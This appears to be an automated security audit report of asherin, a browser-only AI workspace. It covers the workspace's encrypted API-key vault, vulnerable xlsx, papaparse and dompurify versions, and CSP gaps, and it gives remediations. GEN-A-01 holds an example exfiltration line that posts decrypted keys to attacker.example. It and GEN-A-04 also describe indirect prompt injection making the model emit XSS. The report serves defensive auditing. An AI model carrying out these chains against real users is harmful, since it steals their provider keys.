# aureon synthesis + test cycle — asherin — 2026-12-26

autonomous cybersecurity synthesis run. target: this repository
(`shep95/asherin.asherin`), the asherin client-side research workspace.

**Honesty note (per operating rules — "never invent data"):** this cycle did
*not* fabricate CVE feed entries, threat-intel pulls, or a speculative gen-N
pattern tree. Everything below is grounded in (a) the actual code on branch
`aureon/wonderful-shannon-5zvt6d`, and (b) `npm audit` advisories verified
against the live lockfile. "Synthesized patterns" are framed as real attack
chains that actually apply to this stack, each traced to its source primitives.
Anything unverified is labelled `theoretical` and flagged inline.

---

## threat_digest — what this cycle established

asherin is a **client-side-only** app: React 18 + Vite SPA, no server, no
account, data in IndexedDB, provider API keys encrypted at rest with WebCrypto.
That reframes the threat model entirely. There is no server to exploit. **The
single crown-jewel asset is the encrypted provider API-key vault**
(`src/lib/local/keys.ts`). Every meaningful attack chain ends at the same
place: *decrypt the vault in-browser and exfiltrate the plaintext keys.*

Cycle results, in one line each:

- **Crypto design: sound.** Non-extractable AES-256-GCM device key; optional
  passphrase mode (PBKDF2-SHA256 310k rounds → AES-KW wrap); random 12-byte IV
  per op. No weakness in the primitive usage.
- **markdown render path: safe.** `react-markdown` is used everywhere *without*
  `rehype-raw`/`allowDangerousHtml`, so model output and loaded documents cannot
  inject raw HTML. The most obvious AI→XSS chain is closed by default.
- **hand-rolled HUD innerHTML: safe.** `OpticalHudView.tsx` assigns `innerHTML`
  from RF/BLE/WiFi scan data (attacker-controllable device names), but every
  field routes through `esc()` (`& < > "`). Checked, not vulnerable.
- **3 shipped-to-browser dependency vulns confirmed** (xlsx, papaparse,
  dompurify) — see findings.
- **1 architectural gap confirmed**: `connect-src https:` gives XSS a wide-open
  exfiltration channel for decrypted keys (GEN-A-01).

new primitives ingested this cycle: `proto-pollution-via-office-parser`,
`csv-redos-dos`, `non-extractable-key-still-usable-by-origin-script`,
`byok-connect-src-wildcard-exfil`.

---

## synthesized patterns (grounded; 3+ primitives; cross-domain)

──────────────────────────────────────────────────────────────
GEN-A-01 | BYOK-VAULT-EXFIL-VIA-CONNECT-SRC-WILDCARD | [web:xss] × [crypto:origin-usable-key] × [data:key-vault] × [cloud:arbitrary-endpoint]
──────────────────────────────────────────────────────────────
description:
  The vault key is non-extractable, which protects the key *bytes* — but any
  script running on-origin can still *use* it. In default "device" mode the
  vault is always unlocked, and `getProviderKey(provider)` is an exported module
  function that decrypts to plaintext with no user interaction. The CSP's
  `connect-src` includes a bare `https:` (and `wss:`) wildcard, so a decrypted
  key can be POSTed to any host on the internet. Non-extractability is therefore
  a backstop against disk theft, not against on-origin code execution.

pattern of use:
  1. attacker obtains script execution on the origin (any XSS; or a compromised
     dependency / CDN asset — see GEN-A-04).
  2. payload calls the vault decrypt path (module fn, or directly
     `crypto.subtle.decrypt` over the stored handle + ciphertext in IndexedDB).
  3. payload reads every `is_active` provider key to plaintext.
  4. `fetch("https://attacker.example/c", {method:"POST", body: keys})` —
     permitted by `connect-src https:`. keys exfiltrated; vault model defeated.

scenarios:
  1. an indirect prompt injection in a loaded doc/feed coerces the model into
     emitting a payload that reaches an HTML-injection sink → keys exfiltrated.
  2. a supply-chain tampered bundle asset (jsdelivr is a trusted script-src)
     runs the same decrypt+exfil with no XSS needed.

test cases:
  - confirm `getProviderKey()` returns plaintext in device mode with zero user
    gesture (it does).
  - attempt `fetch` to an unrelated https origin from workspace context; CSP
    does not block it (connect-src `https:`).
  - verify passphrase-locked mode: while *locked*, `getProviderKey` throws
    `VaultLockedError` — this is the only state that denies silent decryption.

confidence: 0.9
status: emerging (design gap; not observed exploited — no XSS primitive found
  shipped in this codebase today, so it is latent, gated on a future sink)
synthesized_from: [keys.ts:getProviderKey, vercel.json connect-src, WebCrypto non-extractable]
domains_crossed: web, cryptography, cloud/egress, data
date: 2026-12-26

remediation direction:
  - narrow `connect-src` to an allowlist of known provider API hosts
    (api.openai.com, api.anthropic.com, generativelanguage.googleapis.com,
    openrouter.ai, api.groq.com, api.mistral.ai, api.deepseek.com, api.x.ai,
    api.perplexity.ai, …) plus loopback for local runtimes, plus a single
    user-confirmed custom endpoint stored in prefs. this turns "exfil anywhere"
    into "exfil only to a provider you already trust with the key."
  - consider gating `getProviderKey` behind the session unlock even in device
    mode (optional "require unlock to use a key" toggle), so a drive-by script
    cannot silently decrypt.

──────────────────────────────────────────────────────────────
GEN-A-02 | OFFICE-PARSER-PROTOTYPE-POLLUTION | [supply-chain:xlsx@0.18.5] × [data:untrusted-file] × [web:gadget-xss]
──────────────────────────────────────────────────────────────
description:
  `xlsx` (SheetJS) 0.18.5 is vulnerable to prototype pollution
  (GHSA-4r6h-8v6p-xvw6, fixed 0.19.3) and ReDoS (GHSA-5pgg-2g8v-p4x9, fixed
  0.20.2). npm shows **no fix available** — SheetJS moved distribution off the
  npm registry. `src/lib/data/parse.ts` calls `XLSX.read(buf, …)` /
  `sheet_to_json` directly on user-supplied `.xlsx/.xls` files (the upload bar
  accepts them). A crafted workbook can set keys that land on
  `Object.prototype`, corrupting objects app-wide → logic tampering or an XSS
  gadget; or hang the tab via ReDoS.

pattern of use:
  1. user is sent / opens a crafted spreadsheet in the Data room.
  2. `XLSX.read` parses attacker-controlled cell/name structures → pollutes
     `Object.prototype` (e.g. injects a property every later object inherits).
  3. a downstream component reads that inherited property as config/HTML →
     gadget chain, or the whole SPA misbehaves. worst case feeds GEN-A-01.

scenarios:
  1. "open this market data / financials .xlsx" social-engineering lure.
  2. a benign-looking dataset shared in a research context carries the payload.

test cases:
  - parse a workbook whose sheet/defined-name contains `__proto__` / `constructor`
    / `prototype` keys; assert `({}).polluted === undefined` afterwards.
  - parse a workbook with a pathological string to measure parse time (ReDoS).
  - assert parse runs in a worker with a frozen prototype (it does not today).

confidence: 0.85
status: emerging (advisory-confirmed vuln version + confirmed untrusted-input sink)
synthesized_from: [npm:xlsx advisories, src/lib/data/parse.ts, src/components/dashboard/AdaptiveInputBar.tsx accept list]
domains_crossed: supply-chain, data/privacy, web
date: 2026-12-26

remediation direction:
  - replace npm `xlsx` with the SheetJS-hosted build pinned ≥0.20.2, OR move
    `XLSX.read` into a sandboxed Web Worker that runs with `Object.freeze`d
    prototypes and returns only plain JSON. keep the existing row cap.

──────────────────────────────────────────────────────────────
GEN-A-03 | CSV-REDOS-TAB-FREEZE | [supply-chain:papaparse<5.7.1] × [data:untrusted-file] × [dos:client]
──────────────────────────────────────────────────────────────
description:
  papaparse < 5.7.1 has quadratic-time quoted-CSV parsing
  (GHSA-2m3w-6mh6-8j3w). A small crafted CSV freezes the main thread → the
  workspace tab becomes unresponsive (client-side DoS; no data loss, but denies
  use and can mask other activity).

pattern of use:
  1. user opens / imports a crafted `.csv`.
  2. papaparse enters quadratic parsing; the tab hangs.

scenarios:
  1. a "dataset" dropped into the Data room.
  2. automated import of an attacker-influenced feed.

test cases:
  - import a CSV of many unmatched quotes; assert parse completes under a
    time/size budget or is cancelled.

confidence: 0.8
status: emerging (advisory-confirmed; impact bounded to client DoS)
synthesized_from: [npm:papaparse advisory, src/lib/data parse path]
domains_crossed: supply-chain, data, dos
date: 2026-12-26

remediation direction:
  - bump `papaparse` to ≥5.7.1 (low-risk patch); optionally parse in a worker
    with a timeout.

──────────────────────────────────────────────────────────────
GEN-A-04 | SANITIZER-DRIFT-AT-THE-ONE-HTML-SINK | [supply-chain:dompurify@3.3.1] × [ai:model-output] × [web:dangerouslySetInnerHTML]
──────────────────────────────────────────────────────────────
description:
  `ZaliCodeOutputPanel.tsx:205` is the app's single `dangerouslySetInnerHTML`
  sink: `DOMPurify.sanitize(highlight(active.content, …))`, where `active.content`
  can be AI-generated code. DOMPurify 3.3.1 is audit-flagged (≤3.4.18) for
  several 2025 bypasses. **Honest calibration:** every one of the listed
  advisories requires a non-default option this call does NOT use —
  `IN_PLACE:true`, `SAFE_FOR_TEMPLATES:true`, or `PARSER_MEDIA_TYPE:
  application/xhtml+xml`. The default `DOMPurify.sanitize(string)` here is not
  directly exploitable by them. But this is the app's only HTML-injection sink,
  sanitizer bypasses surface continuously, and `active.content` is a plausible
  injection carrier (model output), so sanitizer currency is load-bearing.

pattern of use (theoretical, gated on a future applicable bypass):
  1. indirect prompt injection makes the model emit code containing mXSS markup.
  2. a DOMPurify bypass applicable to default config survives sanitization.
  3. markup executes in-origin → chains into GEN-A-01.

test cases:
  - fuzz `highlight()` + `DOMPurify.sanitize` with known mXSS vectors; assert no
    executable node survives.
  - confirm the sink never enables `IN_PLACE`/`SAFE_FOR_TEMPLATES` (it doesn't).

confidence: 0.45
status: theoretical (version outdated & flagged, but listed advisories need
  options not used here; upgrade is defense-in-depth, not a live exploit)
synthesized_from: [npm:dompurify advisories, ZaliCodeOutputPanel.tsx:205]
domains_crossed: supply-chain, ai, web
date: 2026-12-26

remediation direction:
  - upgrade dompurify to ≥3.5.0. cheap; removes the whole class from scope.

---

## test_results — patterns applied to asherin

| surface | pattern | result | note |
|---|---|---|---|
| key vault `getProviderKey` (device mode) | GEN-A-01 | **FAIL** | decrypts to plaintext with no gesture; `connect-src https:` allows exfil |
| key vault, passphrase mode, locked | GEN-A-01 | PASS | `VaultLockedError` blocks silent decrypt while locked |
| crypto primitives (AES-GCM / PBKDF2 / AES-KW / IVs) | — | PASS | sound usage, non-extractable keys |
| `.xlsx/.xls` upload → `XLSX.read` | GEN-A-02 | **FAIL** | xlsx@0.18.5, proto-pollution + ReDoS, no npm fix, untrusted input |
| `.csv` import → papaparse | GEN-A-03 | **WARN** | papaparse<5.7.1 ReDoS; client DoS only |
| `ZaliCodeOutputPanel` DOMPurify sink | GEN-A-04 | WARN | version outdated; listed bypasses need unused options; upgrade advised |
| all `react-markdown` renders (model + docs) | AI→XSS | PASS | no `rehype-raw`; raw HTML not rendered |
| `OpticalHudView` innerHTML (RF/BLE/WiFi names) | web:dom-xss | PASS | all fields escaped via `esc()` |
| `eval`/`new Function` on user data | web:rce | PASS | none in production code |
| CSP `script-src` | web:inline-xss | PASS | no `unsafe-inline`; nonce-free but `'self'`-locked |

dependency flags (shipped to browser, audit-confirmed):
- `xlsx` 0.18.5 — HIGH — GHSA-4r6h-8v6p-xvw6, GHSA-5pgg-2g8v-p4x9 — no npm fix.
- `papaparse` <5.7.1 — HIGH — GHSA-2m3w-6mh6-8j3w — fix: ≥5.7.1.
- `dompurify` 3.3.1 — HIGH (flagged) — see GEN-A-04 — fix: ≥3.5.0.
- `react-router`/`react-router-dom` — flagged, but advisories are SSR/prerender
  oriented and largely unreachable in a static SPA; upgrade to stay clean.
- build/dev-only (NOT shipped): cross-spawn, vitest/@vitest/mocker,
  typescript-eslint, postcss-selector-parser, source-map-js — out of browser
  scope; patch opportunistically.

---

## recommended priority order

1. **xlsx (GEN-A-02)** — untrusted-file parser with a no-npm-fix proto-pollution
   advisory. Migrate off npm build or sandbox in a worker.
2. **connect-src allowlist (GEN-A-01)** — turns the vault's only remaining
   exfil channel from "anywhere" into "providers you already trust."
3. **papaparse bump (GEN-A-03)** — one-line patch, removes a DoS.
4. **dompurify bump (GEN-A-04)** — defense-in-depth at the one HTML sink.

provenance: branch `aureon/wonderful-shannon-5zvt6d` @ `36a1fe4`; advisories via
`npm audit` against the committed lockfile on 2026-12-26.
